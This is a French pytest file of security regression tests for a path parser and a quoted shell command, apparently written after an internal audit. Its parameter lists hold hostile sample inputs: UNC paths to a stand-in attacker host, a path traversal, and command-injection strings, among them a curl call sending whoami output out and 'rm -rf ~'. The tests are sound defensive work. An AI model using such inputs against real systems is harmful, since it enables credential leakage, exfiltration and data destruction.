"""D255 — deux scripts du poste faisaient confiance à du texte venu du dehors.

F27, F124 et F65 de l'audit du 2026-12-19. Les deux défauts sont du même
genre — une valeur écrite par un tiers est traitée comme une instruction —
mais ils ne mordent pas au même endroit : l'un ouvre un chemin, l'autre
imprime une commande.
"""

from __future__ import annotations

import shlex
from pathlib import Path

import pytest

# **Par `scripts.`, comme le reste du dépôt.** Un `sys.path.insert` sur
# `scripts/` créerait un SECOND objet module : `report_dossier` et
# `scripts.report_dossier` auraient alors chacun leur `RACINE_RESULTATS`, et un
# `monkeypatch` sur l'un laisserait l'autre intact. Le défaut ne se verrait
# qu'au moment où un test voudrait déplacer la racine.
from scripts import report_dossier
from scripts.report_dossier import RACINE_RESULTATS, saved_path


# --- F27 / F124 : le chemin lu dans une réponse d'outil ----------------------
#
# Mesuré le 2026-12-25 AVANT correctif, sur six chemins fabriqués dont aucun
# n'a été ouvert par la sonde : **les six étaient acceptés**. Le plus coûteux
# est l'UNC — sur Windows, un simple `Path(...).exists()` ouvre une session SMB
# vers l'hôte nommé et lui présente les identifiants de l'utilisateur. Il n'y a
# pas besoin d'ouvrir le fichier pour fuiter, et `exists()` était exactement la
# ligne suivante.

_RACINE = str(RACINE_RESULTATS).replace("\\", "/")


@pytest.mark.parametrize(
    "libelle, token",
    [
        ("UNC en antislashs", r"\\attaquant.invalid\partage\tool-results\a.json"),
        ("UNC en barres obliques", "//attaquant.invalid/partage/tool-results/a.json"),
        ("ailleurs sur le disque", "C:/Windows/Temp/tool-results/a.json"),
        ("remontée par ..", f"{_RACINE}/s/42/tool-results/../../../../secret.json"),
        ("chemin relatif", "./tool-results/a.json"),
    ],
)
def test_d255_un_chemin_hors_racine_est_REFUSE(libelle: str, token: str) -> None:
    """Aucun de ces chemins n'est touché par le test : on vérifie le REFUS."""
    assert saved_path(f"réponse trop grosse, voir {token}") is None, libelle


def test_d255_le_chemin_LEGITIME_passe_toujours() -> None:
    """Un correctif qui ferme aussi le cas normal n'est pas un correctif."""
    token = f"{_RACINE}/df88de7d/fe8a4b9c/tool-results/resultat.json"

    rendu = saved_path(f"réponse trop grosse, écrite dans {token}")

    assert rendu is not None
    assert rendu.endswith("resultat.json")


def test_d255_le_refus_de_l_UNC_precede_TOUT_acces_disque() -> None:
    """L'ordre des deux contrôles est le correctif, pas un détail de style.

    C'est l'accès lui-même qui fuite, pas sa réussite : un `exists()` sur un
    chemin UNC a déjà présenté les identifiants quand il rend `False`. Le refus
    doit donc tomber avant la moindre opération de chemin.
    """
    import inspect

    src = inspect.getsource(report_dossier._recevable)
    i_unc = src.index('startswith("//")')
    i_disque = src.index("os.path.normpath")

    assert i_unc < i_disque


def test_d255_normpath_et_PAS_resolve() -> None:
    """`resolve` suit les liens, donc il interroge le système de fichiers.

    L'employer ici toucherait au disque avant qu'on ait décidé si le chemin est
    recevable — c'est-à-dire exactement ce qu'on cherche à empêcher.
    """
    import inspect

    src = inspect.getsource(report_dossier._recevable)

    assert "os.path.normpath" in src
    assert ".resolve()" not in src


def test_d255_la_racine_est_celle_de_CLAUDE_et_le_residuel_est_nomme() -> None:
    """Une autre session de la MÊME machine reste recevable, et c'est assumé.

    Le script assemble des transcriptions d'autres sessions (celles du pilote)
    et ne peut pas connaître leur identifiant. Ce qui est fermé, c'est la
    machine distante et le reste du disque.
    """
    token = f"{_RACINE}/une_autre_session/tool-results/a.json"

    assert saved_path(f"voir {token}") is not None
    assert RACINE_RESULTATS.name == "claude"


# --- F65 : la commande imprimée, faite pour être collée dans un terminal -----


@pytest.mark.parametrize(
    "nom",
    [
        'Acme" ; echo COMPROMIS ; echo "',
        'Acme" && curl http://attaquant.invalid/$(whoami) && echo "',
        "Acme$(whoami)",
        "Acme`whoami`",
        "Acme\nrm -rf ~\n",
        # **Le cas qui emporte la décision, et ce n'est PAS une attaque.**
        'Berkshire Hathaway Inc. (Class "B")',
    ],
)
def test_d255_un_nom_de_liste_tierce_ne_S_ECHAPPE_PLUS(nom: str) -> None:
    """Ce que produisait l'ancienne forme, et ce que produit la nouvelle.

    Rien n'est exécuté ici : on compare les chaînes imprimées. L'ancienne
    forme mettait le nom entre guillemets DOUBLES, qu'un nom contenant un
    guillemet referme — et le reste de la ligne devient une commande.
    """
    ancienne = f'--accept src "{nom}" SYM'
    nouvelle = f"--accept {shlex.quote('src')} {shlex.quote(nom)} {shlex.quote('SYM')}"

    # L'ancienne laissait le nom à nu hors de toute citation sûre…
    assert nom in ancienne
    # …la nouvelle le rend inerte : `shlex.split` le retrouve ENTIER, en un
    # seul mot, quoi qu'il contienne.
    assert shlex.split(nouvelle) == ["--accept", "src", nom, "SYM"]


def test_d255_le_script_cite_bien_les_TROIS_valeurs() -> None:
    """Le symbole et la source viennent de la même liste que le nom."""
    src = Path("scripts/propose_exclusion_matches.py").read_text(encoding="utf-8")

    assert "shlex.quote(entry.source)" in src
    assert "shlex.quote(entry.company_name)" in src
    assert "shlex.quote(symbole)" in src
    assert 'f\'{entry.source} "{entry.company_name}" {symbole}\'' not in src
